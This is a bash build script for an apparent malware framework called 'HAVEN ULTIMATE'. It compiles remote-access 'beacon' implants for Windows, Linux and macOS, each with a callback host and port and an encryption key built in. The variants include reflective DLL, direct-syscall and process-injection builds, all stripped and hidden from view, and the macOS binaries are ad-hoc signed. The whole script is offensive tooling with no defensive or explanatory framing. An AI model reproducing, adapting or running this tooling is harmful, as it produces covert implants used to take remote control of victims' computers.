#!/bin/bash
# ================================================================
# HAVEN ULTIMATE — Build Script
# Builds all implant variants for all platforms
# ================================================================

set -e

# ─── Colors ──────────────────────────────────────────────────────

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m'

# ─── Banner ─────────────────────────────────────────────────────

echo ""
echo "╔═══════════════════════════════════════════════════════════════╗"
echo "║   HAVEN ULTIMATE — Implant Builder                            ║"
echo "║   Building all implant variants for all platforms             ║"
echo "╚═══════════════════════════════════════════════════════════════╝"
echo ""

print_status() { echo -e "${BLUE}[*]${NC} $1"; }
print_success() { echo -e "${GREEN}[+]${NC} $1"; }
print_warning() { echo -e "${YELLOW}[!]${NC} $1"; }
print_error() { echo -e "${RED}[-]${NC} $1"; }

# ─── Parse Arguments ────────────────────────────────────────────

LHOST="${1:-127.0.0.1}"
LPORT="${2:-80}"
ENCRYPTION="${3:-aes}"
KEY="${4:-0xAA}"

print_status "Build Configuration:"
print_status "  LHOST: $LHOST"
print_status "  LPORT: $LPORT"
print_status "  Encryption: $ENCRYPTION"
print_status "  Key: $KEY"
echo ""

# ─── Create Dist Directories ───────────────────────────────────

mkdir -p implant/windows/dist
mkdir -p implant/linux/dist
mkdir -p implant/macos/dist

# ─── Build Windows Implant ─────────────────────────────────────

print_header() {
    echo ""
    echo -e "${CYAN}════════════════════════════════════════════════════════════════${NC}"
    echo -e "${CYAN}  $1${NC}"
    echo -e "${CYAN}════════════════════════════════════════════════════════════════${NC}"
}

print_header "Building Windows Implants"

if command -v x86_64-w64-mingw32-gcc &> /dev/null; then
    cd implant/windows
    
    # Check if source exists
    if [ ! -f "beacon.c" ]; then
        print_warning "beacon.c not found in implant/windows/"
        cd ../..
    else
        # EXE variant
        print_status "Building Windows EXE..."
        x86_64-w64-mingw32-gcc beacon.c -o dist/beacon.exe \
            -O2 -s -static -mwindows \
            -D\"SERVER=$LHOST\" -D\"PORT=$LPORT\" \
            -D\"ENCRYPTION=$ENCRYPTION\" -D\"ENCRYPTION_KEY=$KEY\" \
            -lwininet -lws2_32 -ladvapi32 -lcrypt32 2>/dev/null || print_warning "EXE build failed"
        
        # DLL variant
        print_status "Building Windows DLL..."
        x86_64-w64-mingw32-gcc -shared beacon.c -o dist/beacon.dll \
            -O2 -s \
            -D\"SERVER=$LHOST\" -D\"PORT=$LPORT\" \
            -D\"ENCRYPTION=$ENCRYPTION\" -D\"ENCRYPTION_KEY=$KEY\" \
            -lwininet -lws2_32 -ladvapi32 -lcrypt32 2>/dev/null || print_warning "DLL build failed"
        
        # Syscall variant
        if [ -f "syscalls.c" ]; then
            print_status "Building Windows Syscall variant..."
            x86_64-w64-mingw32-gcc beacon.c syscalls.c -o dist/beacon_syscall.exe \
                -O2 -s -static -mwindows -DSYSCALL_MODE \
                -D\"SERVER=$LHOST\" -D\"PORT=$LPORT\" \
                -D\"ENCRYPTION=$ENCRYPTION\" -D\"ENCRYPTION_KEY=$KEY\" \
                -lwininet -lws2_32 -ladvapi32 -lcrypt32 2>/dev/null || print_warning "Syscall build failed"
        fi
        
        # Reflective variant
        print_status "Building Windows Reflective DLL..."
        x86_64-w64-mingw32-gcc -shared beacon.c -o dist/beacon_reflective.dll \
            -O2 -s -DREFLECTIVE_MODE \
            -D\"SERVER=$LHOST\" -D\"PORT=$LPORT\" \
            -D\"ENCRYPTION=$ENCRYPTION\" -D\"ENCRYPTION_KEY=$KEY\" \
            -lwininet -lws2_32 -ladvapi32 -lcrypt32 2>/dev/null || print_warning "Reflective build failed"
        
        # Minimal variant
        print_status "Building Windows Minimal variant..."
        x86_64-w64-mingw32-gcc beacon.c -o dist/beacon_minimal.exe \
            -O3 -s -static -mwindows -DMINIMAL_MODE -flto \
            -D\"SERVER=$LHOST\" -D\"PORT=$LPORT\" \
            -D\"ENCRYPTION=$ENCRYPTION\" -D\"ENCRYPTION_KEY=$KEY\" \
            -lwininet -lws2_32 -ladvapi32 -lcrypt32 2>/dev/null || print_warning "Minimal build failed"
        
        # Injection variant
        if [ -f "injection.c" ]; then
            print_status "Building Windows Injection variant..."
            x86_64-w64-mingw32-gcc beacon.c injection.c -o dist/beacon_inject.exe \
                -O2 -s -static -mwindows -DINJECT_MODE \
                -D\"SERVER=$LHOST\" -D\"PORT=$LPORT\" \
                -D\"ENCRYPTION=$ENCRYPTION\" -D\"ENCRYPTION_KEY=$KEY\" \
                -lwininet -lws2_32 -ladvapi32 -lcrypt32 2>/dev/null || print_warning "Injection build failed"
        fi
        
        # Show results
        echo ""
        print_status "Windows build results:"
        for f in dist/*; do
            if [ -f "$f" ]; then
                size=$(du -h "$f" | cut -f1)
                print_success "  $(basename $f) ($size)"
            fi
        done
    fi
    
    cd ../..
else
    print_warning "mingw-w64 not found. Skipping Windows builds"
    print_status "Install with: apt-get install mingw-w64 (Linux) or brew install mingw-w64 (macOS)"
fi

# ─── Build Linux Implant ───────────────────────────────────────

print_header "Building Linux Implants"

if command -v gcc &> /dev/null; then
    cd implant/linux
    
    if [ ! -f "beacon.c" ]; then
        print_warning "beacon.c not found in implant/linux/"
        cd ../..
    else
        # Standard variant
        print_status "Building Linux Standard..."
        gcc -O2 -s beacon.c -o dist/beacon \
            -D\"SERVER=$LHOST\" -D\"PORT=$LPORT\" \
            -D\"ENCRYPTION=$ENCRYPTION\" -D\"ENCRYPTION_KEY=$KEY\" \
            -lcurl -lssl -lcrypto -ljansson -lpthread -ldl 2>/dev/null || print_warning "Standard build failed"
        
        # Static variant
        print_status "Building Linux Static..."
        gcc -O2 -s -static beacon.c -o dist/beacon_static \
            -D\"SERVER=$LHOST\" -D\"PORT=$LPORT\" \
            -D\"ENCRYPTION=$ENCRYPTION\" -D\"ENCRYPTION_KEY=$KEY\" \
            -lcurl -lssl -lcrypto -ljansson -lpthread -ldl 2>/dev/null || print_warning "Static build failed"
        
        # Minimal variant
        print_status "Building Linux Minimal..."
        gcc -Os -s -DMINIMAL_MODE beacon.c -o dist/beacon_minimal \
            -D\"SERVER=$LHOST\" -D\"PORT=$LPORT\" \
            -D\"ENCRYPTION=$ENCRYPTION\" -D\"ENCRYPTION_KEY=$KEY\" \
            -lcurl -lssl -lcrypto -ljansson -lpthread -ldl 2>/dev/null || print_warning "Minimal build failed"
        
        echo ""
        print_status "Linux build results:"
        for f in dist/*; do
            if [ -f "$f" ]; then
                size=$(du -h "$f" | cut -f1)
                print_success "  $(basename $f) ($size)"
            fi
        done
    fi
    
    cd ../..
else
    print_warning "gcc not found. Skipping Linux builds"
fi

# ─── Build macOS Implant ───────────────────────────────────────

print_header "Building macOS Implants"

if command -v clang &> /dev/null; then
    cd implant/macos
    
    if [ ! -f "beacon.c" ]; then
        print_warning "beacon.c not found in implant/macos/"
        cd ../..
    else
        # Standard variant
        print_status "Building macOS Standard..."
        clang -O2 -s beacon.c -o dist/beacon \
            -D\"SERVER=$LHOST\" -D\"PORT=$LPORT\" \
            -D\"ENCRYPTION=$ENCRYPTION\" -D\"ENCRYPTION_KEY=$KEY\" \
            -lcurl -lssl -lcrypto -ljansson -lpthread -ldl \
            -framework CoreFoundation -framework ApplicationServices 2>/dev/null || print_warning "Standard build failed"
        
        # Static variant
        print_status "Building macOS Static..."
        clang -O2 -s -static beacon.c -o dist/beacon_static \
            -D\"SERVER=$LHOST\" -D\"PORT=$LPORT\" \
            -D\"ENCRYPTION=$ENCRYPTION\" -D\"ENCRYPTION_KEY=$KEY\" \
            -lcurl -lssl -lcrypto -ljansson -lpthread -ldl \
            -framework CoreFoundation -framework ApplicationServices 2>/dev/null || print_warning "Static build failed"
        
        # Minimal variant
        print_status "Building macOS Minimal..."
        clang -Os -s -DMINIMAL_MODE beacon.c -o dist/beacon_minimal \
            -D\"SERVER=$LHOST\" -D\"PORT=$LPORT\" \
            -D\"ENCRYPTION=$ENCRYPTION\" -D\"ENCRYPTION_KEY=$KEY\" \
            -lcurl -lssl -lcrypto -ljansson -lpthread -ldl \
            -framework CoreFoundation -framework ApplicationServices 2>/dev/null || print_warning "Minimal build failed"
        
        # Codesign
        if command -v codesign &> /dev/null; then
            print_status "Signing macOS binaries..."
            for f in dist/*; do
                if [ -f "$f" ]; then
                    codesign -s - "$f" 2>/dev/null || print_warning "Failed to sign $(basename $f)"
                fi
            done
        fi
        
        echo ""
        print_status "macOS build results:"
        for f in dist/*; do
            if [ -f "$f" ]; then
                size=$(du -h "$f" | cut -f1)
                print_success "  $(basename $f) ($size)"
            fi
        done
    fi
    
    cd ../..
else
    print_warning "clang not found. Skipping macOS builds"
fi

# ─── Summary ───────────────────────────────────────────────────

echo ""
print_header "Build Complete!"

echo ""
echo -e "${GREEN}╔═══════════════════════════════════════════════════════════════╗${NC}"
echo -e "${GREEN}║  Build Summary                                               ║${NC}"
echo -e "${GREEN}║                                                               ║${NC}"
echo -e "${GREEN}║  Output Directories:                                         ║${NC}"
echo -e "${GREEN}║    implant/windows/dist/  - Windows binaries                  ║${NC}"
echo -e "${GREEN}║    implant/linux/dist/    - Linux binaries                   ║${NC}"
echo -e "${GREEN}║    implant/macos/dist/    - macOS binaries                   ║${NC}"
echo -e "${GREEN}║                                                               ║${NC}"
echo -e "${GREEN}║  Configuration:                                              ║${NC}"
echo -e "${GREEN}║    LHOST: $LHOST                                             ║${NC}"
echo -e "${GREEN}║    LPORT: $LPORT                                             ║${NC}"
echo -e "${GREEN}║    Encryption: $ENCRYPTION                                   ║${NC}"
echo -e "${GREEN}║                                                               ║${NC}"
echo -e "${GREEN}║  Usage:                                                      ║${NC}"
echo -e "${GREEN}║    ./build.sh <lhost> <lport> <encryption> <key>            ║${NC}"
echo -e "${GREEN}║    Example: ./build.sh 192.168.1.100 80 aes 0xAA            ║${NC}"
echo -e "${GREEN}║                                                               ║${NC}"
echo -e "${GREEN}╚═══════════════════════════════════════════════════════════════╝${NC}"
echo ""
